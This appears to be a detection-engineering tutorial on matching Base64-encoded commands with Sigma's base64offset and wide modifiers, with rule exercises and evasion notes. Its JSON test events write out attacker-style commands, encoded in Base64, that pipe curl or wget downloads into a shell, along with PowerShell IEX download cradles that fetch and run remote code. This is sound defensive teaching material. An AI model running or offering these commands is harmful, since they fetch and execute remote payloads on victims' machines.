---
icon: hunt
title: Base64 offsets
description: Match Base64-encoded commands at any byte alignment, including PowerShell's UTF-16 encoded commands.
badges: ["base64offset", "wide", "filters"]
attack: ["T1027", "T1059.001"]
---

Suppose you decode a command during an investigation and find a URL you recognise. When you search for the same address across your other hosts, even the event you started with can be missing from the results. The command line in the log still contains the Base64 text.

You might try encoding the address before you search. The difficulty is that the same address can look different depending on where it falls in the command.

Sigma's `base64` modifier encodes a value in isolation, including any padding. To recognise the value in a longer command, you can use `base64offset` to account for all three positions it can occupy in a group of bytes. The examples below show why those positions matter, first on Linux and then in PowerShell.

## Logs to collect

<LogsToCollect />

## Base64 bit groups

Base64 takes three bytes at a time. It splits their 24 bits into four groups of six and maps each group to one character from `A-Z`, `a-z`, `0-9`, `+` and `/`.

Take `htt` first. The bytes `0x68 0x74 0x74` split into the groups 26, 7, 17 and 52, which encode as `aHR0`. The final `p` starts a new group. Since the example ends there, the encoder adds `=` as padding, and `http` becomes `aHR0cA==`.

Hover over a character in the explorer and follow the highlighted bits back to the letters they came from.

<Base64Explorer text="http" :offsets="false" />

Notice how a single output character can take bits from two neighbouring bytes. That explains why a literal search such as `contains: 'http'` misses the encoded text, and why moving the same word along by a byte changes the characters you need to look for.

## The naive rule

Try the rule against the four Linux command lines below. Two decode a script and pipe it to a shell, while the Python example decodes the URL itself. You want to pick up all three and ignore the last command, which only reports uptime.

```sigma live exercise focus="7-10"
title: URL hidden in Base64
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    CommandLine|contains:
      - 'http://'
      - 'https://'
  condition: selection
level: medium
```
```json events
[
  {"_expect": true, "_note": "An attacker pipes a base64 curl download into sh, URL at offset 2", "CommandLine": "echo Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjcveC5zaCB8IHNo | base64 -d | sh"},
  {"_expect": true, "_note": "An attacker pipes a base64 wget download into bash, URL at offset 1", "CommandLine": "echo d2dldCAtcU8tIGh0dHBzOi8vMjAzLjAuMTEzLjcveSB8IGJhc2g= | base64 -d | bash"},
  {"_expect": true, "_note": "An attacker uses Python to fetch a base64 URL, encoded at offset 0", "CommandLine": "python3 -c \"import base64,urllib.request;urllib.request.urlopen(base64.b64decode('aHR0cDovLzIwMy4wLjExMy43L3o=').decode())\""},
  {"_expect": false, "_note": "A user decodes a base64 uptime command that holds no URL", "CommandLine": "echo dXB0aW1l | base64 -d | sh"}
]
```

Only the harmless event passes, and only because nothing in it looks like a URL. Before reading on, try to fix the rule in the editor by adding `|base64` between `CommandLine` and `|contains`, then watch the completion bar.

## Fixing it with `base64offset`

The `base64` modifier encodes the whole value once, padding included. Encoding `http://` gives you `aHR0cDovLw==`. If the bytes for `http://` are followed by the rest of the address, the encoder has more input to work with and the padding disappears.

Now consider what comes before the address. Count the bytes in front of it in each example below and see where the first letter falls in a group of three.

| Bytes before `http://` | Example command | What `http://` becomes |
| --- | --- | --- |
| A multiple of 3 | `http://203.0.113.7/z` | `aHR0cDovL` |
| One more than a multiple of 3 | `wget -qO- https://...` (10 bytes) | `h0dHA6Ly`, or `h0dHBzOi8v` for https |
| Two more than a multiple of 3 | `curl -s http://...` (8 bytes) | `odHRwOi8v` |

`base64offset` searches for the middle of the encoded string, which stays fixed for a given offset. Move `http://` along by one or two bytes in the explorer below to see it happen. The dashed characters at each edge mix in bits from the neighbouring bytes, so they change with context.

<Base64Explorer text="http://" :offset="1" />

Try changing `|base64` to `|base64offset` in the editor. All four events should now behave as expected. Compare the patterns in the converted query with the fragments you saw in the explorer.

```sigma live focus="7-10"
title: URL hidden in Base64
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    CommandLine|base64offset|contains:
      - 'http://'
      - 'https://'
  condition: selection
level: medium
```
```json events
[
  {"_expect": true, "_note": "An attacker pipes a base64 curl download into sh, URL at offset 2", "CommandLine": "echo Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjcveC5zaCB8IHNo | base64 -d | sh"},
  {"_expect": true, "_note": "An attacker pipes a base64 wget download into bash, URL at offset 1", "CommandLine": "echo d2dldCAtcU8tIGh0dHBzOi8vMjAzLjAuMTEzLjcveSB8IGJhc2g= | base64 -d | bash"},
  {"_expect": true, "_note": "An attacker uses Python to fetch a base64 URL, encoded at offset 0", "CommandLine": "python3 -c \"import base64,urllib.request;urllib.request.urlopen(base64.b64decode('aHR0cDovLzIwMy4wLjExMy43L3o=').decode())\""},
  {"_expect": false, "_note": "A user decodes a base64 uptime command that holds no URL", "CommandLine": "echo dXB0aW1l | base64 -d | sh"}
]
```

The converted query has six wildcard patterns. Each of the two values needs a pattern for each of the three offsets. If you wrote the list by hand and missed one, the query could still run while overlooking every command with that alignment.

Plain `base64` can work when the value starts at the beginning of the encoded text and its length is a multiple of three bytes. Otherwise the padding added when you encode the value separately may be missing from the log.

## PowerShell and UTF-16

PowerShell's [`-EncodedCommand`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_pwsh) switch expects Base64 of UTF-16LE text, which looks nothing like the Linux examples above. Every ASCII letter is followed by a zero byte. The `wide` modifier handles that by converting the value to UTF-16LE before `base64offset` encodes it. Matching the encoded content also means it does not matter whether the attacker spelled the switch `-e`, `-ec` or `-enc`.

Your monitoring agent also runs encoded PowerShell. Every few minutes it checks `http://127.0.0.1`, and you'd like those checks to stop triggering the rule. As you try an exclusion for that address, watch what happens to the other commands in the test events.

```sigma live exercise focus="15-19"
title: Encoded PowerShell fetches a URL
id: 0f6e7d33-6b0e-4c5e-9a57-3f1d2c8b9a10
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    Image|endswith:
      - '\powershell.exe'
      - '\pwsh.exe'
  selection_url:
    CommandLine|wide|base64offset|contains:
      - 'http://'
      - 'https://'
  filter_local:
    CommandLine|wide|base64offset|contains:
      - 'http://localhost'
      - 'http://127.0.0.1'
  condition: all of selection_* and not filter_local
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker launches hidden encoded PowerShell from cmd to download and run a script", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA3AC8AYQAuAHAAcwAxACcAKQA="},
  {"_expect": true, "_note": "An attacker runs encoded pwsh from cmd to download an exe over HTTPS", "Image": "C:\\Program Files\\PowerShell\\7\\pwsh.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "pwsh -enc JAB1AD0AJwBoAHQAdABwAHMAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA3AC8AYgAnADsAaQB3AHIAIAAkAHUAIAAtAE8AdQB0AEYAaQBsAGUAIAAkAGUAbgB2ADoAVABFAE0AUABcAGIALgBlAHgAZQA="},
  {"_expect": false, "_note": "The Contoso monitor agent runs encoded PowerShell to check a localhost health endpoint", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Program Files\\Contoso\\Monitor\\monitor-agent.exe", "CommandLine": "powershell -enc SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAAaAB0AHQAcAA6AC8ALwAxADIANwAuADAALgAwAC4AMQA6ADgAMAA4ADAALwBoAGUAYQBsAHQAaAAgAC0AVQBzAGUAQgBhAHMAaQBjAFAAYQByAHMAaQBuAGcA"},
  {"_expect": false, "_note": "A user decodes a base64 uptime command that holds no URL", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\explorer.exe", "CommandLine": "powershell -enc RwBlAHQALQBQAHIAbwBjAGUAcwBzACAAfAAgAFMAbwByAHQALQBPAGIAagBlAGMAdAAgAEMAUABVACAALQBEAGUAcwBjAGUAbgBkAGkAbgBnAA=="},
  {"_expect": true, "_note": "An attacker hides a real download behind a decoy localhost request", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "powershell -enc aQB3AHIAIABoAHQAdABwADoALwAvADEAMgA3AC4AMAAuADAALgAxAC8AIAAtAFUAcwBlAEIAYQBzAGkAYwBQAGEAcgBzAGkAbgBnADsAIABJAEUAWAAgACgAaQB3AHIAIABoAHQAdABwADoALwAvADIAMAAzAC4AMAAuADEAMQAzAC4ANwAvAGMAIAAtAFUAcwBlAEIAYQBzAGkAYwBQAGEAcgBzAGkAbgBnACkALgBDAG8AbgB0AGUAbgB0AA=="}
]
```

The last event contains a request to `http://127.0.0.1/` as well as a download from outside the machine. Since `filter_local` matches anywhere in the command, the exclusion hides both requests.

Before reading on, try to keep the monitoring job quiet without losing that last event. Look at which program started PowerShell in each case.

## Excluding by parent

> [!SUCCESS]- Show the answer
> Check the recorded parent process. Adding a second URL to the command won't change that field, though you'll still need to verify which process your sensor reports as the parent and whether you can trust that path. Keep the exclusion in a separate filter file. The monitoring agent is a fact about your environment rather than about the technique. It will trip your other PowerShell rules as well. A [Sigma filter](https://sigmahq.io/docs/meta/filters.html) names the rules it applies to by `id`, and the converter adds its condition to each of them.

```sigma live focus="2"
title: Encoded PowerShell fetches a URL
id: 0f6e7d33-6b0e-4c5e-9a57-3f1d2c8b9a10
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    Image|endswith:
      - '\powershell.exe'
      - '\pwsh.exe'
  selection_url:
    CommandLine|wide|base64offset|contains:
      - 'http://'
      - 'https://'
  condition: all of selection_*
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker launches hidden encoded PowerShell from cmd to download and run a script", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA3AC8AYQAuAHAAcwAxACcAKQA="},
  {"_expect": true, "_note": "An attacker runs encoded pwsh from cmd to download an exe over HTTPS", "Image": "C:\\Program Files\\PowerShell\\7\\pwsh.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "pwsh -enc JAB1AD0AJwBoAHQAdABwAHMAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA3AC8AYgAnADsAaQB3AHIAIAAkAHUAIAAtAE8AdQB0AEYAaQBsAGUAIAAkAGUAbgB2ADoAVABFAE0AUABcAGIALgBlAHgAZQA="},
  {"_expect": false, "_note": "The Contoso monitor agent runs encoded PowerShell to check a localhost health endpoint", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Program Files\\Contoso\\Monitor\\monitor-agent.exe", "CommandLine": "powershell -enc SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAAaAB0AHQAcAA6AC8ALwAxADIANwAuADAALgAwAC4AMQA6ADgAMAA4ADAALwBoAGUAYQBsAHQAaAAgAC0AVQBzAGUAQgBhAHMAaQBjAFAAYQByAHMAaQBuAGcA"},
  {"_expect": false, "_note": "A user decodes a base64 uptime command that holds no URL", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\explorer.exe", "CommandLine": "powershell -enc RwBlAHQALQBQAHIAbwBjAGUAcwBzACAAfAAgAFMAbwByAHQALQBPAGIAagBlAGMAdAAgAEMAUABVACAALQBEAGUAcwBjAGUAbgBkAGkAbgBnAA=="},
  {"_expect": true, "_note": "An attacker hides a real download behind a decoy localhost request", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "powershell -enc aQB3AHIAIABoAHQAdABwADoALwAvADEAMgA3AC4AMAAuADAALgAxAC8AIAAtAFUAcwBlAEIAYQBzAGkAYwBQAGEAcgBzAGkAbgBnADsAIABJAEUAWAAgACgAaQB3AHIAIABoAHQAdABwADoALwAvADIAMAAzAC4AMAAuADEAMQAzAC4ANwAvAGMAIAAtAFUAcwBlAEIAYQBzAGkAYwBQAGEAcgBzAGkAbgBnACkALgBDAG8AbgB0AGUAbgB0AA=="}
]
```
```yaml filter focus="6-12"
title: Contoso monitoring agent health checks
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 0f6e7d33-6b0e-4c5e-9a57-3f1d2c8b9a10 # Encoded PowerShell fetches a URL
    - 3b6ab547-8ec2-4991-b9d2-2b06702a48d7 # PowerShell download cradle
  selection:
    ParentImage: 'C:\Program Files\Contoso\Monitor\monitor-agent.exe'
    CommandLine|wide|base64offset|contains: 'http://127.0.0.1'
  condition: not selection
```

In the converted query, look for the `NOT (...)` clause. The last event still alerts because the command runs under `cmd.exe`. If the monitoring agent triggers a different rule, you can add that rule's ID to `rules:` and convert it with the same filter.

Keep exclusions for encoded rules in Sigma rather than in the SIEM, where a reviewer can't read them. The converted Splunk query for this rule and filter runs to 542 characters with nine encoded fragments. Your reviewer couldn't tell `http://127.0.0.1` from `http://127.0.0.2` in it, whereas in the filter file the same change is a one-line diff that anyone can read.

## Hunting tips

Collect PowerShell event 4104 alongside the command line, as script block logging records the decoded text of an `-EncodedCommand` and of payloads unpacked with XOR, ROT13 or Base64 at run time. Mandiant's write-up also notes that PowerShell 5.0 logs blocks that match its list of suspicious techniques at warning level even when script block logging is off, so check for warning-level 4104 events before you assume you have nothing.

`base64offset` only finds text that the Base64 carries unchanged. Gzip it first and the URL is gone, but the gzip header (`1f 8b 08`) encodes to `H4sI` at the start of the blob, which SigmaHQ's gzip rule pairs with `FromBase64String` and `MemoryStream`. Reversed strings beat it too, and mdecrevoisier's service rule looks for `gnirtS46esaBmorF` in new services for that reason.

Long scripts split across several 4104 records, and token-level obfuscation survives script block logging. Daniel Bohannon's Revoke-Obfuscation reassembles the blocks with `Get-RvoScriptBlock` and scores each script for obfuscation, which suits a weekly hunt better than a rule.

## Testing with Atomic Red Team

Pass the [Atomic Red Team test](/docs/detection-as-code/deployment#run-one-atomic-by-hand) a command that holds a URL, as its default one doesn't. The test encodes a PowerShell command and runs it with `-EncodedCommand`. The command below only prints the address, and the Windows rule should still find it.

```powershell
$guid = 'a50d5a97-2531-499e-a1de-5544c74432c6'
$url = @{ powershell_command = 'Write-Host https://example.com' }
Invoke-AtomicTest T1027 -TestGuids $guid -InputArgs $url
```

## Recordings in Labs

<LabsRecordings tests="T1059.001-17 T1059.001-15" />

## Sigma rules on GitHub

| Rule | Repository | Covers |
| --- | --- | --- |
| [PowerShell Base64 Encoded IEX Cmdlet](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_powershell_base64_iex.yml) | SigmaHQ/sigma | `base64offset` for UTF-8 `IEX`, plus hand-written UTF-16 fragments where this page uses `wide` |
| [PowerShell Base64 Encoded FromBase64String Cmdlet](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_powershell_base64_frombase64string.yml) | SigmaHQ/sigma | An encoded command that decodes a second layer |
| [Suspicious Encoded PowerShell Command Line](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_powershell_base64_encoded_cmd.yml) | SigmaHQ/sigma | The first characters of common encoded scripts after `-e`, such as ` JAB` for a leading `$` |
| [Suspicious FromBase64String Usage On Gzip Archive](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_powershell_frombase64string_archive.yml) | SigmaHQ/sigma | Gzip payloads that `base64offset` cannot see, through the `H4sI` header |
| [Linux Base64 Encoded Pipe to Shell](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/process_creation/proc_creation_lnx_base64_execution.yml) | SigmaHQ/sigma | `base64` piped into `sh` or `bash`, whatever the payload says |
| [Base64 MZ Header In CommandLine](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_susp_inline_base64_mz_header.yml) | SigmaHQ/sigma | A Windows executable passed inline as Base64 |
| [Suspicious Encoded Scripts in a WMI Consumer](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/wmi_event/sysmon_wmi_susp_encoded_scripts.yml) | SigmaHQ/sigma | `base64offset` on Sysmon WMI consumer destinations |
| [Encoded PowerShell payload deployed via service](https://github.com/mdecrevoisier/SIGMA-detection-rules/blob/main/windows-os/win-os-payload%20encoded%20PowerShell%20deployed%20via%20service.yaml) | mdecrevoisier/SIGMA-detection-rules | Events 4697 and 7045 with `FromBase64String`, reversed too (experimental) |

## References

- [Sigma modifiers](https://sigmahq.io/docs/basics/modifiers.html)
- [Sigma specification: Modifiers](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-appendix-modifiers.md)
- [SigmaHQ: Filters](https://sigmahq.io/docs/meta/filters.html)
- [PowerShell: about_PowerShell_exe and -EncodedCommand](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_powershell_exe)
- [PowerShell: about_Pwsh](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_pwsh)
- [SigmaHQ: Suspicious Execution of Powershell with Base64](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_powershell_encode.yml)
- [SigmaHQ: Suspicious PowerShell Download](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/powershell/powershell_script/posh_ps_susp_download.yml)
- [Mandiant: Greater Visibility Through PowerShell Logging](https://cloud.google.com/blog/topics/threat-intelligence/greater-visibility)
- [Daniel Bohannon: Revoke-Obfuscation](https://github.com/danielbohannon/Revoke-Obfuscation)
- [PowerShell: about_Logging_Windows](https://github.com/MicrosoftDocs/PowerShell-Docs/blob/main/reference/7.5/Microsoft.PowerShell.Core/About/about_Logging_Windows.md)
- [ATT&CK T1027: Obfuscated Files or Information](https://attack.mitre.org/techniques/T1027/)
- [ATT&CK T1059.001: PowerShell](https://attack.mitre.org/techniques/T1059/001/)
- [Unit 42: Pulling Back the Curtains on EncodedCommand PowerShell Attacks](https://unit42.paloaltonetworks.com/unit42-pulling-back-the-curtains-on-encodedcommand-powershell-attacks/)
